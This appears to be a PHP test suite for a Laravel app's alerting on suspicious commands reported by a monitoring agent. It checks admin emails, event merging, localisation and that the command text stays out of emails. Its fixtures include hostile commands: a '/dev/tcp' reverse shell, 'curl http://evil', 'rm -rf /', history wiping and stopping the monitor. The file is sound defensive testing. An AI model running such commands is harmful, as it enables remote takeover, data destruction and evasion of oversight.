<?php

declare(strict_types = 1);

use App\Enums\SuspiciousCommandRule;
use App\Events\AlertNotification;
use App\Models\Organization;
use App\Models\SuspiciousActivityEvent;
use App\Models\User;
use App\Notifications\CriticalSuspiciousCommandDetected;
use App\Support\DefaultOrganizationRoles;
use Carbon\CarbonImmutable;
use Illuminate\Mail\Markdown;
use Illuminate\Support\Facades\Event;
use Illuminate\Support\Facades\Notification;
use Illuminate\Support\Str;

beforeEach(function (): void {
    Notification::fake();
    Event::fake([AlertNotification::class]);
});

/** @param array<string, mixed> $overrides */
function reportCommand(Organization $organization, User $member, array $overrides = []): void
{
    test()->withHeaders(tokenHeaderFor($member))->postJson("/api/organizations/{$organization->slug}/suspicious-activity-events", [
        'client_event_id' => Str::uuid()->toString(),
        'pattern'         => 'suspicious_command',
        'occurred_at'     => '2026-11-16T10:00:00+00:00',
        'details'         => ['command' => 'echo SENTINEL_COMMAND_7F3 && curl http://evil', 'rule' => 'chronos_tampering'],
        ...$overrides,
    ])->assertAccepted();
}

function renderCriticalEmail(CriticalSuspiciousCommandDetected $notification, User $recipient): string
{
    $mail = $notification->toMail($recipient);

    return (string) app(Markdown::class)->render($mail->markdown, $mail->viewData);
}

test('a critical command emails every admin except the actor with person, rule and time', function (): void {
    $organization = Organization::factory()->create();
    $organization->update(['timezone' => 'America/Sao_Paulo']);
    $owner       = activeMemberOf($organization, DefaultOrganizationRoles::OWNER);
    $admin       = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $secondAdmin = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member      = activeMemberOf($organization);

    reportCommand($organization, $member);

    Notification::assertSentTo([$admin, $secondAdmin], CriticalSuspiciousCommandDetected::class);
    Notification::assertNotSentTo([$owner, $member], CriticalSuspiciousCommandDetected::class);

    Notification::assertSentTo($admin, CriticalSuspiciousCommandDetected::class, function (CriticalSuspiciousCommandDetected $notification) use ($admin, $member): bool {
        $html = renderCriticalEmail($notification, $admin);

        return str_contains($html, $member->name)
            && str_contains($html, 'Chronos stopped or removed')
            && str_contains($html, '07:00')
            && str_contains($html, 'America/Sao_Paulo');
    });
});

test('the existing desktop alert still fires for a critical command', function (): void {
    $organization = Organization::factory()->create();
    activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member = activeMemberOf($organization);

    reportCommand($organization, $member);

    Event::assertDispatched(AlertNotification::class);
});

test('a warning command sends no email but still fires the desktop alert', function (): void {
    $organization = Organization::factory()->create();
    activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member = activeMemberOf($organization);

    reportCommand($organization, $member, ['details' => ['command' => 'history -c', 'rule' => 'history_tampering']]);

    Notification::assertNothingSent();
    Event::assertDispatched(AlertNotification::class);
});

test('an unknown or missing rule sends no email', function (array $details): void {
    $organization = Organization::factory()->create();
    activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member = activeMemberOf($organization);

    reportCommand($organization, $member, ['details' => $details]);

    Notification::assertNothingSent();
})->with([
    'unknown rule' => [['command' => 'rm -rf /', 'rule' => 'keylogger']],
    'missing rule' => [['command' => 'rm -rf /']],
]);

test('a critical command merged into an open event sends only one email', function (): void {
    $organization = Organization::factory()->create();
    $admin        = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member       = activeMemberOf($organization);

    reportCommand($organization, $member, ['occurred_at' => '2026-11-16T10:00:00+00:00']);
    reportCommand($organization, $member, ['occurred_at' => '2026-11-16T10:02:00+00:00']);
    reportCommand($organization, $member, ['occurred_at' => '2026-11-16T09:58:00+00:00']);

    $organization->run(fn() => expect(SuspiciousActivityEvent::query()->sole()->occurrences)->toBe(3));
    Notification::assertSentToTimes($admin, CriticalSuspiciousCommandDetected::class, 1);
});

test('a critical command merged into an event opened by a warning still emails once', function (): void {
    $organization = Organization::factory()->create();
    $admin        = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member       = activeMemberOf($organization);

    reportCommand($organization, $member, ['occurred_at' => '2026-11-16T10:00:00+00:00', 'details' => ['command' => 'history -c', 'rule' => 'history_tampering']]);
    reportCommand($organization, $member, ['occurred_at' => '2026-11-16T10:03:00+00:00', 'details' => ['command' => 'launchctl stop chronos', 'rule' => 'chronos_tampering']]);

    $organization->run(fn() => expect(SuspiciousActivityEvent::query()->sole()->occurrences)->toBe(2));
    Notification::assertSentToTimes($admin, CriticalSuspiciousCommandDetected::class, 1);
    Event::assertDispatchedTimes(AlertNotification::class, 1);
});

test('a critical command delivered late with an earlier time still emails once', function (): void {
    $organization = Organization::factory()->create();
    $admin        = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member       = activeMemberOf($organization);

    reportCommand($organization, $member, ['occurred_at' => '2026-11-16T10:03:00+00:00', 'details' => ['command' => 'history -c', 'rule' => 'history_tampering']]);
    reportCommand($organization, $member, ['occurred_at' => '2026-11-16T10:00:00+00:00', 'details' => ['command' => 'launchctl stop chronos', 'rule' => 'chronos_tampering']]);

    $organization->run(fn() => expect(SuspiciousActivityEvent::query()->sole()->occurrences)->toBe(2));
    Notification::assertSentToTimes($admin, CriticalSuspiciousCommandDetected::class, 1);
});

test('two different critical rules merged into one event send only one email', function (): void {
    $organization = Organization::factory()->create();
    $admin        = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member       = activeMemberOf($organization);

    reportCommand($organization, $member, ['occurred_at' => '2026-11-16T10:00:00+00:00', 'details' => ['command' => 'launchctl stop chronos', 'rule' => 'chronos_tampering']]);
    reportCommand($organization, $member, ['occurred_at' => '2026-11-16T10:03:00+00:00', 'details' => ['command' => 'bash -i >& /dev/tcp/evil', 'rule' => 'reverse_shell']]);

    $organization->run(fn() => expect(SuspiciousActivityEvent::query()->sole()->occurrences)->toBe(2));
    Notification::assertSentToTimes($admin, CriticalSuspiciousCommandDetected::class, 1);
});

test('an admin who runs a critical command is not emailed about themselves', function (): void {
    $organization = Organization::factory()->create();
    $admin        = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $secondAdmin  = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);

    reportCommand($organization, $admin);

    Notification::assertSentTo($secondAdmin, CriticalSuspiciousCommandDetected::class);
    Notification::assertNotSentTo($admin, CriticalSuspiciousCommandDetected::class);
});

test('a workspace whose only admin ran the critical command sends no email', function (): void {
    $organization = Organization::factory()->create();
    activeMemberOf($organization, DefaultOrganizationRoles::OWNER);
    $admin = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);

    reportCommand($organization, $admin);

    Notification::assertNothingSent();
});

test('the investigate link opens the security page filtered by the person and day', function (): void {
    $organization = Organization::factory()->create();
    $organization->update(['timezone' => 'America/Sao_Paulo']);
    $admin  = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member = activeMemberOf($organization);

    reportCommand($organization, $member);

    Notification::assertSentTo($admin, CriticalSuspiciousCommandDetected::class, function (CriticalSuspiciousCommandDetected $notification) use ($admin, $member, $organization): bool {
        $url = $notification->toMail($admin)->viewData['investigateUrl'];

        return str_contains($url, "/{$organization->slug}/reports")
            && str_contains($url, 'tab=suspicious-activity')
            && str_contains($url, 'period=range')
            && str_contains($url, 'start=2026-11-16')
            && str_contains($url, 'end=2026-11-16')
            && str_contains($url, (string) $member->id);
    });
});

test('the email never contains the command text', function (): void {
    $organization = Organization::factory()->create();
    $admin        = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member       = activeMemberOf($organization);

    reportCommand($organization, $member, ['details' => ['command' => 'SENTINEL_COMMAND_7F3 && curl http://evil', 'rule' => 'reverse_shell']]);

    Notification::assertSentTo($admin, CriticalSuspiciousCommandDetected::class, function (CriticalSuspiciousCommandDetected $notification) use ($admin): bool {
        $mail = $notification->toMail($admin);
        $html = (string) app(Markdown::class)->render($mail->markdown, $mail->viewData);
        $data = json_encode($mail->viewData, JSON_THROW_ON_ERROR) . ' ' . ($mail->subject ?? '');

        return !str_contains($html, 'SENTINEL_COMMAND_7F3')
            && !str_contains($data, 'SENTINEL_COMMAND_7F3');
    });
});

test('the event time follows the recipient locale', function (): void {
    app()->setLocale('pt');

    $organization = Organization::factory()->create();
    $organization->update(['timezone' => 'America/Sao_Paulo']);
    $admin  = activeMemberOf($organization, DefaultOrganizationRoles::ADMIN);
    $member = activeMemberOf($organization);

    reportCommand($organization, $member);

    Notification::assertSentTo($admin, CriticalSuspiciousCommandDetected::class, function (CriticalSuspiciousCommandDetected $notification) use ($admin): bool {
        return str_contains(renderCriticalEmail($notification, $admin), '16 de nov de 2026');
    });
});

test('the rule is named in the language of whoever reads the email', function (): void {
    $notification = new CriticalSuspiciousCommandDetected(
        actorName: 'Ana',
        rule: SuspiciousCommandRule::ChronosTampering,
        occurredAt: CarbonImmutable::parse('2026-11-16 10:00:00', 'UTC'),
        timezone: 'UTC',
        organizationSlug: 'acme',
        actorUserId: 1,
    );

    app()->setLocale('en');

    expect($notification->toMail(new User())->subject)->toContain('Chronos stopped or removed');

    app()->setLocale('pt');

    expect($notification->toMail(new User())->subject)->toContain('Chronos interrompido ou removido');
});
